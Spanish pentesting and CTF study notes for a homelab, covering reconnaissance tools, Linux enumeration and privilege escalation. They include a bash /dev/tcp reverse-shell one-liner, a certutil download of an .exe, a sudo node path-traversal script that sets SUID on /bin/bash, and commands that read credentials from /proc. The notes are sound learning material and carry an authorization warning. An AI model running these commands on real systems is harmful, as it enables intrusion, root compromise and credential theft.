# Apuntes

Apuntes de <usuario> (pentesting / CTF casero / auditoría del homelab).
El agente (Hermes) arma el entorno; <usuario> ejecuta los ataques en sus propias
máquinas y pasa las notas en crudo; el agente las enriquece y documenta.

> ⚠️ **Regla de oro:** solo escanear/ejecutar contra equipos y redes propias o con
> autorización explícita. El uso sin permiso es ilegal. En el homelab aplica; en
> CTF usa las máquinas del laboratorio.
> Las secciones marcadas "a limpiar al rehacer la máquina" son notas de campo
> (IPs/rutas específicas del lab) y deben resetearse al montar la máquina de nuevo.

---

## Índice

0. [Clasificacion por fase](#clasificacion-por-fase)
1. [Reconocimiento](#1-reconocimiento)
   - 1.1 [Nmap — escaneo de puertos](#11-nmap--escaneo-de-puertos)
   - 1.2 [WhatWeb — fingerprinting web](#12-whatweb--fingerprinting-web)
   - 1.3 [Wfuzz — fuzzing de rutas web](#13-wfuzz--fuzzing-de-rutas-web)
   - 1.4 [Gobuster — fuerza bruta de directorios (+ vhost/subdominios)](#14-gobuster)
   - 1.5 [SearchSploit — buscar exploits](#15-searchsploit--buscar-exploits)
   - 1.6 [OS fingerprinting con ping (TTL)](#16-os-fingerprinting-con-ping-ttl)
   - 1.7 [Detectar firewall activo (puertos filtered / TTL variable)](#17-detectar-firewall-activo-puertos-filtered--ttl-variable)
2. [Enumeración post-explotación](#2-enumeración-post-explotación)
   - 2.1 [Enumeración básica de Linux](#21-enumeración-básica-de-linux)
   - 2.2 [Cheatsheet CLI — grep -i / bat / base64](#22-cheatsheet-cli)
   - 2.3 [Escalada: sudo + node + path traversal → SUID bash](#23-escalada-sudo-node)
   - 2.4 [Enumerar procesos y puertos con proc](#24-enumerar-procesos-y-puertos-con-proc)
3. [Acceso / Transferencia / Cracking](#3-acceso--transferencia--cracking)
   - 3.1 [Servidor HTTP con Python](#31-servidor-http-con-python)
   - 3.2 [Listener con Netcat + reverse shell](#32-listener-con-netcat--reverse-shell)
   - 3.3 [Tratamiento de consola (upgrade a TTY)](#33-tratamiento-de-consola-upgrade-a-tty)
   - 3.4 [Hashcat — crackeo de hashes](#34-hashcat--crackeo-de-hashes)
4. [Explotación web](#4-explotación-web)
   - 4.1 [Inyección de comandos (Command Injection)](#41-inyección-de-comandos-command-injection)
   - 4.2 [Burp Suite + FoxyProxy (interceptar tráfico)](#42-burp-suite--foxyproxy)
   - 4.3 [NoSQL injection (login Node.js)](#43-nosql-injection-login-nodejs)
   - 4.4 [Inyección en PDF](#44-inyección-en-pdf)
   - 4.5 [HackTricks (página de apoyo)](#45-hacktricks-página-de-apoyo)
5. [Movimiento / persistencia / túneles](#5-movimiento--persistencia--túneles)
   - 5.1 [Túneles y reenvío de puertos con SSH](#51-túneles-y-reenvío-de-puertos-con-ssh)
6. [Writeups (máquinas resueltas)](#6-writeups-máquinas-resueltas)
   - 6.1 [Escalada a root vía Docker y montar sda2](#61-escalada-a-root-vía-docker-y-montar-sda2)
   - 6.2 [Alert (HTB) — estrategia sxc](#62-alert-htb--estrategia-sxc)
   - 6.3 [XSS → os.system RCE → SUID bash](#63-xss--osystem-rce--suid-bash)
   - 6.4 [Sea (HTB) — dashboard root RCE](#64-sea-htb--dashboard-root-rce)
   - 6.5 [FTP anónimo (HTB) — flag desde archivo](#65-ftp-anónimo-htb--flag-desde-archivo)
   - 6.6 [Admirer (HTB) — Adminer + PYTHONPATH hijack → SUID bash](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
   - 6.7 [Analytics (eWPT) — Docker fingerprinting + fuzzing + proxies](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
   - 6.8 [Antique (HTB) — SNMP + telnet + DirtyPipe + chisel + CUPS](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
   - 6.9 [Arctic (HTB) — ColdFusion JSP RCE + JuicyPotato (SeImpersonate)](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
7. [Windows / Active Directory](#7-windows--active-directory)
   - 7.1 [Enumeración SMB](#71-enumeración-smb-escaneo-de-máquinas-windows)
   - 7.2 [Group Policy Preferences](#72-group-policy-preferences-groupxml--gpp-decrypt)
   - 7.3 [Enumeración con rpcclient](#73-enumeración-de-dominio-con-rpcclient)
   - 7.4 [AS-REP roasting](#74-as-rep-roasting-y-enumeración-de-usuarios-sin-contraseña)
   - 7.5 [Kerberoasting](#75-kerberoasting-getuserspns--john)
   - 7.6 [Acceso remoto (psexec.py)](#76-acceso-remoto--ejecución-psexecpy)
   - 7.7 [Envenenamiento de tránsito (Responder + NTLM relay)](#77-envenenamiento-de-tránsito-responder--ntlm-relay)
   - 7.8 [IPv6 poisoning (mitm6)](#78-ipv6-poisoning-mitm6)
   - 7.9 [SOCKS + proxychains (pivoting/SAM)](#79-socks--proxychains-pivotingsam)
   - 7.10 [Shells remotos (psexec/wmiexec/evil-winrm)](#710-shells-remotos-psexecwmiexcevil-winrm)
   - 7.11 [NTDS dump + pass-the-hash](#711-ntds-dump--pass-the-hash)
8. [Flujo típico (cadena de herramientas)](#8-flujo-típico-cadena-de-herramientas)
9. [Teclado — layout ES (CTF)](#9-teclado--layout-es-ctf)
10. [Índice por tema (tecnicas y herramientas)](#10-indice-por-tema)
11. [Recursos y cheatsheets externos](#11-recursos-y-cheatsheets-externos)

---

## Clasificacion por fase

*recon / explotacion / escalamiento* — atajo por fase del pentest. Para cada técnica, el writeup real donde se usó.
El índice por tema está en [§10](#10-indice-por-tema); el flujo lineal en [§8](#8-flujo-típico-cadena-de-herramientas).

**Por tema** (indice [§10](#10-indice-por-tema)):
- [Enumeracion de puertos](#101-enumeracion-de-puertos) · [Enumeracion web](#102-enumeracion-web) · [SMB, FTP, SSH](#103-smb-ftp-ssh)
- [Escalada de privilegios en Linux](#104-escalada-de-privilegios-en-linux) · [Explotacion de vulnerabilidades](#105-explotacion-de-vulnerabilidades)
- [Movimiento lateral y tuneles](#106-movimiento-lateral-y-tuneles) · [Windows y AD](#107-windows-y-active-directory) · [Contenedores y Docker](#108-contenedores-y-docker) · [Otros servicios y payloads](#109-otros-servicios-y-payloads)

**Recursos externos**: [§11](#11-recursos-y-cheatsheets-externos) — PayloadsAllTheThings (payloads web por vulnerabilidad), InternalAllTheThings (AD/internal) y CVE Exploits.

# 1. Reconocimiento
- **Escaneo de puertos / servicios**: `nmap` (`--script http-enum`, `-sU` UDP top-ports) → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash), [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- **Buscar exploits conocidos**: `searchsploit` → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- **Fuzzing de subdominios / vhost**: `wfuzz -H "Host: FUZZ.<dominio>"` → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- **Crackeo de hashes / contraseñas**: Crackstation → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- **Captura de tráfico ICMP**: `tcpdump -i <if> icmp -n` → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- **Fingerprinting de tecnologías / OS**: `whatweb`, `gobuster`, TTL con ping → [§1.2](#12-whatweb--fingerprinting-web), [§1.6](#16-os-fingerprinting-con-ping-ttl)
- **Detección de contenedor / Docker**: `hostname`, `ip a`, `env` (creds), codename/hits → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)

### 2. Explotacion
- **Web**:
  - Adminer + `LOAD DATA LOCAL INFILE` → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
  - XSS → `os.system` RCE → SUID bash → [§6.3](#63-xss--osystem-rce--suid-bash)
  - Dashboard RCE (root) → [§6.4](#64-sea-htb--dashboard-root-rce)
  - ColdFusion (Adobe) RCE vía JSP (`msfvenom java/jsp_shell_reverse_tcp`) → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
  - Path traversal → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
  - CUPS log injection (`cupsctl ErrorLog=/etc/passwd`) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
  - Fuzzing / command injection / NoSQL / PDF → [§4](#4-explotación-web)
- **Reverse shells** (una vez tienes RCE):
  - `bash -i >& /dev/tcp/<ip>/<port> 0>&1` → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
  - `nc` / `rlwrap nc -nlvp 443` (listener) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups), [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
  - Mejorar a TTY: `python -c 'import pty; pty.spawn("/bin/bash")'` → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
  - `telnet` `exec` (desde impresora) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- **Servicios**:
  - SNMP: `snmpwalk -c public -v2c`, decodificar hex `echo <hex> | xxd -ps -r` → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
  - FTP anónimo (flag desde archivo) → [§6.5](#65-ftp-anónimo-htb--flag-desde-archivo)
- **Proxy de herramientas por Burp**: `requests` con `proxies=burp` → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)

### 3. Escalamiento de privilegios
**Linux**
- **SUID bash**: `os.system('chmod u+s /bin/bash')` → [§6.3](#63-xss--osystem-rce--suid-bash), [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- **PYTHONPATH hijack** (sudo ejecuta script Python) → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- **DirtyPipe (CVE-2022-0847)**: compilar con `gcc` en /tmp → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- **Montar sda2** (Docker → root) → [§6.1](#61-escalada-a-root-vía-docker-y-montar-sda2)
- Básicos: `sudo -l`, enumeración Linux → [§2.1](#21-enumeración-básica-de-linux), [§2.3](#23-escalada-sudo-node)
- **Enumerar procesos/puertos con `/proc`** → [§2.4](#24-enumerar-procesos-y-puertos-con-proc)

**Windows**
- **SeImpersonatePrivilege + JuicyPotato** (`JP.exe -t * -l ...`) → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- **nc.exe (eternallybored)** para el listener → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- **certutil** (descargar binarios: `certutil.exe -f -urlcache -split http://<ip>:8000/x.exe`) → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- Enumeración: `whoami /priv`, `cd C:\`, `dir /r /s user.txt` → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- Active Directory completo (SMB, GPP, rpcclient, AS-REP, Kerberoasting, psexec) → [§7](#7-windows--active-directory)

**Transferencia de archivos / pivoting (ambos SO)**
- `python3 -m http.server 8000` (servir .exe) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups), [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- `wget` → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- **chisel** (túnel server/client `R:4444:localhost:4444`) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- SSH `-L` → [§5.1](#51-túneles-y-reenvío-de-puertos-con-ssh)

# 1. Reconocimiento

## 1.1 Nmap — escaneo de puertos

### Comando base (escaneo rápido de todos los puertos TCP)
Corrección del comando que anoté en la primera sesión de apuntes:
```
nmap -p- --open -T5 -v -n <IP>
```

### Variante rápida (versión actual — definitiva de <usuario>)
Máxima velocidad, triple verbose, sin resolución DNS y sin host-discovery:
```
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn <ip> -oG <archivo>
```
- `-sS` — SYN stealth scan (manda SYN, no completa el three-way handshake): rápido y
  sigiloso. **Requiere root** → ejecutar con `sudo`; si no, Nmap cae a TCP connect
  (`-sT`) y pierde sigilo/velocidad.
- `--min-rate 5000` — piso de 5000 paquetes/seg (se quitó `-T5`; el ritmo lo manda
  solo `--min-rate`).
- `-vvv` — triple verbose (más que `-v`): detalle extra durante el escaneo.
- `-n` — NO hace resolución DNS inversa → acelera y evita ruido de red.
- `-Pn` — salta el host discovery (no manda ping). Clave si el firewall bloquea
  ping o el objetivo (IoT/router) no responde a ping pero sí tiene puertos abiertos.
- `-oG <archivo>` — guarda en formato **grepable** (una línea por host). Fácil de
  parsear con `grep`/`awk`/`cut`. Alternativas: `-oN` (normal), `-oX` (XML),
  `-oA` (todos los formatos).
- Nota: a 5000 pps los 65 535 puertos TCP se recorren en segundos. En redes con
  pérdida puede saltarse puertos abiertos → bajar a `--min-rate 1000` si hace falta
  precisión. `-Pn` + `-sS` igual necesitan `sudo`.

### Enumeración de servicios y versiones (fase 2)
Una vez que el escaneo rápido dio los puertos abiertos, se enumeran con scripts por
defecto y detección de versiones:
```
nmap -sC -sV -p22,500 <ip> -oN targeted
```
- `-sC` — ejecuta los scripts NSE por defecto (banner, info útil sin ser intrusivo).
- `-sV` — version detection: identifica servicio y versión (`OpenSSH 8.9`, `Apache 2.4.41`).
- `-p22,500` — lista explícita de puertos a enumerar (sustituir por los abiertos del escaneo).
- `-oN targeted` — guarda en formato **normal** (lectura humana). El archivo `targeted`
  se puede ver luego con resaltado (ver §2.2, `bat targeted -l java`).

### Bandera por bandera
- `-p-` — escanea los 65 535 puertos TCP (por defecto solo prueba los 1 000 más comunes).
- `--open` — muestra únicamente puertos abiertos.
- `-T5` — plantilla "agresiva" (lo más rápido). Ruidoso; puede perder puertos en redes
  inestables → usa `-T4` si hay pérdida de paquetes.
- `-v` — verbose.
- `<IP>` — objetivo (IPv4 del host a escanear).

### Notas / siguientes pasos
- Detección de SO: añadir `-O`.
- Escaneo UDP (más lento): `-sU --top-ports 100`.
- Scripts específicos: `--script <nombre>` (ej. `vuln`, `http-enum`, `ssl-enum-ciphers`).
- Guardar resultados: `-oN salida.txt`, `-oX salida.xml`, `-oA`.
- **Homelab (premisa "CG-NAT = seguro"):** el escaneo externo no llega por CG-NAT,
  pero un contenedor comprometido puede hacer egreso/C2 hacia afuera — cubrir también
  ingress + egreso IPv6.

### Cuándo usarlo
Reconocimiento activo contra un objetivo autorizado (homelab / máquina CTF). Nunca
contra redes ajenas sin permiso.

---

## 1.2 WhatWeb — fingerprinting web

**Qué es:** reconoce tecnologías de sitios web: CMS (WordPress, Drupal, Joomla),
lenguajes (PHP, Python, Ruby), frameworks (Flask, Django, Express, Laravel),
servidores (Apache, nginx, IIS). Se usa tras nmap que deje un puerto web abierto
(80, 443, 8080, 5000...) para saber con qué tratas antes de profundizar.

**Comando base:**
```
whatweb http://10.10.50.100:5000
```
- Apunta a la URL **con esquema** (`http://` o `https://`). El ejemplo es un
  servicio web en puerto 5000 (típico de apps Flask/dev o paneles internos).
- Devuelve firmas detectadas, p. ej. `Apache[2.4.41]`, `Flask`, `Python[3.8]`, `jQuery`, `Bootstrap`.

**Flags útiles:**
- `-v` — verbose por plugin.
- `-a N` — nivel de agresividad 1-4 (más = más sondeos y ruido).
- `-t N` — hilos en paralelo.
- `-i archivo` — lee objetivos desde un archivo (una URL por línea).
- `-o archivo` — guarda resultados (.txt, .json, .xml).
- `--no-errors` — suprime errores de conexión.
- `-u "User-Agent"` — cambia el User-Agent.
- `-l` — lista todos los plugins disponibles.

**Cuándo usarlo:** reconocimiento web, tras nmap con puerto HTTP/HTTPS abierto, para
identificar CMS/framework/servidor y luego buscar exploits o rutas típicas.

---

## 1.3 Wfuzz — fuzzing de rutas web

**Qué es:** fuerza bruta de rutas/directorios/archivos en un servidor web usando un
diccionario. Descubre paneles admin ocultos, APIs, respaldos, rutas no enlazadas.

**Comando base:**
```
wfuzz -c -t 200 --hc=404 -w <RUTA_DEL_DICCIONARIO> http://<OBJETIVO>/FUZZ
```
- `-c` — colorea la salida.
- `-t 200` — 200 hilos en paralelo (rápido).
- `--hc=404` — oculta respuestas 404 (lo que no existe) → ves solo lo que responde distinto.
- `-w <RUTA>` — wordlist (diccionario de rutas). SecLists:
  `/usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt`
- `FUZZ` — placeholder que wfuzz reemplaza por cada palabra del diccionario.

**Ejemplo real (HTB *Sea*):**
```
wfuzz -c -t 200 --hc=404 -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt http://sea.htb/FUZZ
```
Descubre el panel de administración oculto que luego es víctima de inyección de
comandos (ver §4.1 / §6.4).

**Cuándo usarlo:** fase de enumeración web, tras WhatWeb, para encontrar rutas ocultas.

---

## 1.4 Gobuster — fuerza bruta de directorios (+ vhost/subdominios)

**Qué es:** *web content discovery*: fuerza bruta de rutas, directorios y archivos con
un diccionario. Útil para paneles ocultos, archivos `.php`, backups.

**Instalación:**
- En Kali/Parrot ya viene; si no: `sudo apt install gobuster seclists`
- Diccionario SecLists: `/usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt`
  (o clonar: `git clone https://github.com/danielmiessler/SecLists`)

**Comando base (directorios + extensión php):**
```
gobuster dir -u http://alert.htb \
  -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -x php
```
- `dir` — modo directorios/archivos.
- `-u` — URL objetivo.
- `-w` — wordlist.
- `-x php` — también prueba rutas con extensión `.php`.

**Flags vistos en la máquina Alert:**
- `-t 200` — hilos en paralelo.
- `-r` — seguir redirecciones (HTTP 3xx).
- `--append-domain` — añade el dominio al final de cada palabra del diccionario.
  Útil para enumerar **subdominios / vhosts** (combinado con `alert.htb`).

**Enumerar subdominios (modo `vhost`):**
Para listar subdominios/vhosts de una máquina directamente (en vez de solo rutas):
```
gobuster vhost -u http://<ip_de_la_maquina> -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 200 --append-domain
```
- `vhost` — modo enumeración de virtual hosts (subdominios DNS).
- `-u` — URL base (el dominio objetivo, p.ej. `http://10.10.10.10` o `http://maquina.htb`).
- `-w` — wordlist de subdominios (DNS). Ruta típica:
  `/usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt`.
- `-t 200` — hilos en paralelo.
- `--append-domain` — añade el dominio base a cada palabra (p.ej. `admin.maquina.htb`).

**Encaje en el flujo:** Nmap → WhatWeb → **Gobuster/Wfuzz** → SearchSploit → nc →
TTY → enum-linux → escalada.

---

## 1.5 SearchSploit — buscar exploits

**Qué es:** la CLI de **Exploit-DB**: busca en la base de datos local de exploits/PoCs
por servicio, versión o palabra clave. Se usa tras identificar tecnologías con
`nmap -sV` o `whatweb`, para ver si existe un exploit conocido contra esa versión.

> **Exploit-DB** (exploit-db.com) es el repositorio público del que se obtienen los
> exploits para servidores, CMS, frameworks, SO, apps, etc. SearchSploit consulta esa
> base **local/offline** (la descarga y la mantiene con `-u`); `-w` opcionalmente
> también consulta la web en línea.

**Comando base:**
```
searchsploit <término>
```
Ejemplos:
```
searchsploit Apache 2.4.41
searchsploit "WordPress 5.4"
searchsploit Flask
```

**Flags útiles:**
- `-h` — ayuda completa.
- `-t` / `--title` — busca solo en el título del exploit (más preciso).
- `-e` / `--exact` — coincidencia exacta.
- `-w` / `--www` — también busca en la web online de Exploit-DB.
- `-m` / `--mirror` — copia el exploit encontrado a `./` para usarlo/leerlo.
- `-x` / `--examine` — muestra el contenido del exploit directamente.
- `--nmap archivo.xml` — lee un escaneo nmap en XML (`-oX`) y busca exploits
  automáticamente para cada servicio/versión.
- `-u` / `--update` — actualiza la base local.

**Flujo típico:**
1. `nmap -sC -sV -p<PUERTOS> <ip> -oX scan.xml` (detecta versiones).
2. `searchsploit --nmap scan.xml` (busca exploits para esas versiones).
3. `searchsploit -m <ruta_del_exploit>` para copiarlo y revisarlo.

**Cuándo usarlo:** fase de explotación, ya con servicio+versión, buscar exploit
conocido. Verifica siempre la versión exacta y lee el código antes de ejecutar nada.

---

## 1.6 OS fingerprinting con ping (TTL)

**Qué es:** forma rápida de adivinar si la máquina objetivo es **Linux o Windows**
solo mandando un `ping`, sin herramientas extra. Se basa en el **TTL** (*Time To Live*)
del paquete ICMP de respuesta: cada SO arranca con un TTL base y se va restando 1 por
cada router (hop) en el camino; al responder, el TTL que ves en tu lado delata el SO
de origen.

**Valores típicos (TTL en la respuesta):**
- **~64** → Linux / Unix (base 64).
- **~128** → Windows (base 128).
- **~255** → equipos de red (routers/switches, Cisco, etc.).

**Comando (Linux/Mac):**
```bash
ping -c 1 <IP>
```
Mira la línea `ttl=` en la respuesta, p.ej. `64 bytes from <IP>: icmp_seq=1 ttl=128 time=12.3 ms`.

**En Windows (PowerShell/cmd):**
```cmd
ping -n 1 <IP>
```

**Lectura rápida:**
- `ttl=128` → casi seguro Windows.
- `ttl=63` / `ttl=64` → casi seguro Linux (63 = base 64 menos 1 hop de por medio).

**Caveats (importante):**
- El TTL puede verse reducido por firewalls, NAT o routers en el trayecto, así que es
  una **pista, no una certeza** (Linux a 1 hop puede verse como 63).
- Varios SO permiten cambiar el TTL base, y algunos firewalls lo reescriben.
- Para confirmar usa `nmap -O <IP>` (OS detection real) o el fingerprinting de servicios.
- En CTF/Homelab: útil para decidir rápido si atacas con tooling de Windows
  (Impacket, evil-winrm) o de Linux (LinPEAS, bash).

---

## 1.7 Detectar firewall activo (puertos filtered / TTL variable)

**Qué es:** durante la fase de reconocimiento (ver §1.1), hay dos síntomas
prácticos que sugieren que hay un **firewall / packet filter / IDS** activo
delante del objetivo. Detectarlos a tiempo ayuda a ajustar la velocidad del
escaneo y a elegir técnicas de evasión en vez de machacar contra el filtro.

**1) Muchos puertos como `filtered` en nmap.** Cuando Nmap reporta una
proporción alta de puertos `filtered` (frente a `open`/`closed`), significa que
los paquetes se están **descartando silenciosamente (drop)**: no hubo respuesta
ni SYN/ACK ni RST. Un host sin firewall suele contestar `closed` (RST claro) en
los puertos que no escucha; un "muro" de `filtered` apunta a filtrado activo en
el medio.
```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn <ip>
```
Si ves la mayoría de puertos `filtered`, sospecha de firewall. Para confirmar si
el filtrado es simétrico puedes comparar un escaneo SYN (`-sS`) con uno ACK
(`-sA`): el sondeo ACK interpela el estado de la conexión y suele revelar las
reglas del firewall (los puertos filtrados por regla de estado responden distinto
a SYN y a ACK).

**2) TTL errático entre pings consecutivos a la misma IP.** El TTL debería ser
estable para un mismo destino (ver §1.6: Linux ~64, Windows ~128). Si en pings
seguidos a la misma IP el TTL salta de forma errática (p.ej. `63 → 128 → 64`),
algo está **reescribiendo o manipulando** el paquete en el camino — típico de
firewalls *stateful*, NAT o balanceadores que tocan el TTL.
```bash
for i in 1 2 3 4 5; do ping -c 1 <IP> | grep -oP 'ttl=\K[0-9]+'; done
```
Un mismo destino debería devolver siempre el mismo TTL; una variación grande
entre muestras indica un dispositivo intermedio que altera el paquete.

> ⚠️ Ambas son *pistas*, no certezas. El TTL también puede variar por rutas
> distintas (ECMP), por NAT o simplemente por pérdida de paquetes. Confirma
> siempre con `nmap -O` (OS detection) y escaneos direccionales antes de
> concluir que hay firewall.

---

# 2. Enumeración post-explotación

## 2.1 Enumeración básica de Linux

Tras conseguir una shell (reverse/cualquiera), correr estos para entender el entorno
antes de escalar.

**Usuario, grupos y privilegios:**
```
id
whoami
groups
```
- `id` muestra tu UID/GID y grupos (p.ej. `sudo` gid 27, `docker`).

**Usuarios y shells:**
```
grep "sh$" /etc/passwd
ls -l /home/
```
- `grep "sh$"` lista cuentas con shell (candidatos a usuarios reales).
- `ls -l /home/` lista subdirectorios (cada uno suele ser un usuario); con `ls -l`
  ves dueño/grupo (pistas de quién es admin).

**Permisos sudo:**
```
sudo -l
```
- Lista qué comandos puedes ejecutar como root (sin pedir password muchas veces).
- Ejemplo relevante de privesc: `(ALL) /usr/bin/node /usr/local/scripts/*.js` → ver §2.3.

**Binarios SUID (escalada clásica):**
```
find / -perm -4000 -type f 2>/dev/null
```
- Encuentra binarios con bit SUID (se ejecutan como su dueño, típicamente root).

**Red:**
```
ip a
ip r
ss -nltp
lsof -i
```
- `ip a` / `ip r` — interfaces y rutas.
- `ss -nltp` — puertos en escucha (TCP). `-n` números, `-l` listening, `-t` TCP,
  `-p` proceso. Muestra en qué interfaz: `0.0.0.0` = todas; `127.0.0.1` = solo
  localhost → puede requerir túnel SSH (§5.1). Filtra: `ss -nltp | grep 8080`.
- `lsof -i` — todas las conexiones/escuchas de red activas (útil en tu máquina para
  depurar el listener, p.ej. `lsof -i :443`).

**Sistema / distro:**
```
lsb_release -a
```
- Muestra la distribución y el **codename** de Linux (p.ej. `Ubuntu 22.04 jammy`,
  `Debian 12 bookworm`). Útil para buscar exploits/kernel específicos de esa versión.

**Cuándo usarlo:** inmediatamente después de estabilizar la shell (ver §3.3).

---

## 2.2 Cheatsheet CLI — grep -i / bat / base64

Comandos generales de Linux/CLI usados durante el pentesting (buscar/filtrar/ver).

**Búsqueda sin distinguir mayúsculas/minúsculas (`grep -i`):**
```
grep -i "juan" lista.txt
```
- `-i` (ignore-case) — encuentra `juan`, `Juan`, `JUAN`, `JuAn`...
- Útil para no perder coincidencias por capitalización (usuarios, rutas, texto en servicios).
- Variantes: `grep -ri "juan" /ruta` (recursivo), `grep -in "juan" lista.txt` (nº línea),
  `grep -iv "juan" lista.txt` (invierte), `comando | grep -i "patron"` (filtra salida,
  p.ej. `nmap ... | grep -i open`).

### Ver archivo con resaltado de lenguaje (`bat -l`)
Para "abrir con cat" forzando un lenguaje de resaltado (p.ej. ver un output de escaneo
como Java), se usa **`bat`** (un reemplazo de `cat` con resaltado de sintaxis):
```
bat targeted -l java
```
- `bat` — clone de `cat` con coloreado y números de línea; si no está, `apt install bat`
  (en algunas distros el binario es `batcat`).
- `targeted` — archivo a ver (p.ej. el output `-oN targeted` de nmap de la §1.1).
- `-l java` — fuerza el resaltado como Java (`-l` = language). Útil para leer outputs
  grandes resaltando la sintaxis deseada.
> Nota de voz-a-texto: se dictó "cat" pero el flag `-l <lenguaje>` corresponde a `bat`.

### Decodificar base64
```
echo -n '<la cadena de base64>' | base64 -d; echo
```
- `base64 -d` decodifica la cadena. `echo -n` evita un salto extra que corrompa el
  input; el `; echo` final añade salto de línea para que la salida no pegue con el
  prompt. (Ya se usó en el writeup Alert, §6.2, para decodificar la respuesta del admin.)

---

## 2.3 Escalada: sudo + node + path traversal → SUID bash

**Escenario:** `sudo -l` revela que puedes ejecutar node sobre archivos `.js` bajo una
ruta fija, pero con **path traversal** puedes apuntar a un script tuyo fuera de ella.

**Detectar el permiso (sudo -l):**
```
(ALL) /usr/bin/node /usr/local/scripts/*.js
```
- Significa: puedes correr `sudo node` sobre **cualquier** archivo que termine en `.js`
  dentro de `/usr/local/scripts/`. La wildcard `*.js` parece limitarte a ese directorio,
  pero el path se puede escapar.

**Escapar la ruta con path traversal:**
```
sudo node /usr/local/scripts/../../../../tmp/malicious.js
```
- Los `../` suben fuera de `/usr/local/scripts/` hasta llegar a `/tmp/malicious.js`, que
  **sí** cumple "termina en `.js`" y por tanto pasa el filtro del sudoers. Así ejecutas
  tu script como root.

**El script malicioso (`/tmp/malicious.js`):** inyecta el bit SUID en `/bin/bash`:
```js
const { execSync } = require('child_process');
execSync('chmod u+s /bin/bash');
```
- Al correr `sudo node .../malicious.js`, `/bin/bash` queda con SUID → se ejecuta como root.

**Consolidar shell de root:**
```
bash -p
```
- `bash -p` conserva el EUID root del binario SUID → shell de root.

**Por qué funciona:** el sudoers valida solo el patrón `*.js` del argumento, no que el
archivo esté realmente dentro de `/usr/local/scripts/`; el path traversal engaña el
filtro. Desde node (root) escribes el SUID en bash y escalas.

**Lecciones:**
- Ante `(ALL) /usr/bin/node /ruta/*.js`, piensa en path traversal para ejecutar tu `.js`.
- SUID bash (`chmod u+s /bin/bash` + `bash -p`) es la privesc clásica desde RCE como root.
- Siempre correr `sudo -l` tras la shell inicial (§2.1).

---

## 2.4 Enumerar procesos y puertos con proc

Tras la shell inicial, `/proc` deja ver qué proceso está detrás de cada puerto abierto sin
instalar nada: identificas el binario/servicio, sacas su versión y saltas a `searchsploit`
o a la búsqueda de CVE ([§1.5](#15-searchsploit--buscar-exploits),
[§11.2](#112-qué-carpeta-usar-según-la-fase)).

### Leer la línea de comandos de un proceso
`/proc/<PID>/cmdline` trae los argumentos **separados por NUL**, no por espacios:

```bash
tr '\0' ' ' < /proc/1234/cmdline; echo
xargs -0 echo < /proc/1234/cmdline
```

Barrer todos los PIDs:

```bash
for p in /proc/[0-9]*; do printf '%s: ' "${p##*/}"; tr '\0' ' ' < "$p/cmdline" 2>/dev/null; echo; done
```

Otros archivos del mismo PID que complementan:

```bash
readlink -f /proc/<PID>/exe         # binario real que corre
readlink -f /proc/<PID>/cwd         # directorio de trabajo
tr '\0' '\n' < /proc/<PID>/environ  # entorno (a veces credenciales, ver §6.7)
ls -l /proc/<PID>/fd/               # descriptores; sockets como socket:[inode]
grep -E 'Uid|Name' /proc/<PID>/status # con qué usuario corre
```

### Cruzar PID con puerto
`cmdline` por sí solo no dice el puerto; se cruza con:

```bash
ss -tulnp                # muestra users:(("nginx",pid=1234,fd=6))
netstat -tulnp           # clasico (netstat -nat aparece en §6.8)
lsof -i -P -n
fuser -n tcp 8080
```

Si no hay `ss`/`lsof`, se resuelve por inode: el `socket:[inode]` de `/proc/<PID>/fd/`
contra el campo inode de `/proc/net/tcp` (y `tcp6`, `udp`).

### Del servicio al exploit
1. `ss -tulnp` o `/proc/<PID>/cmdline` → nombre del servicio y ruta del binario.
2. Versión: `<binario> --version`, `dpkg -l | grep <servicio>`, banners con `curl`/`nc`.
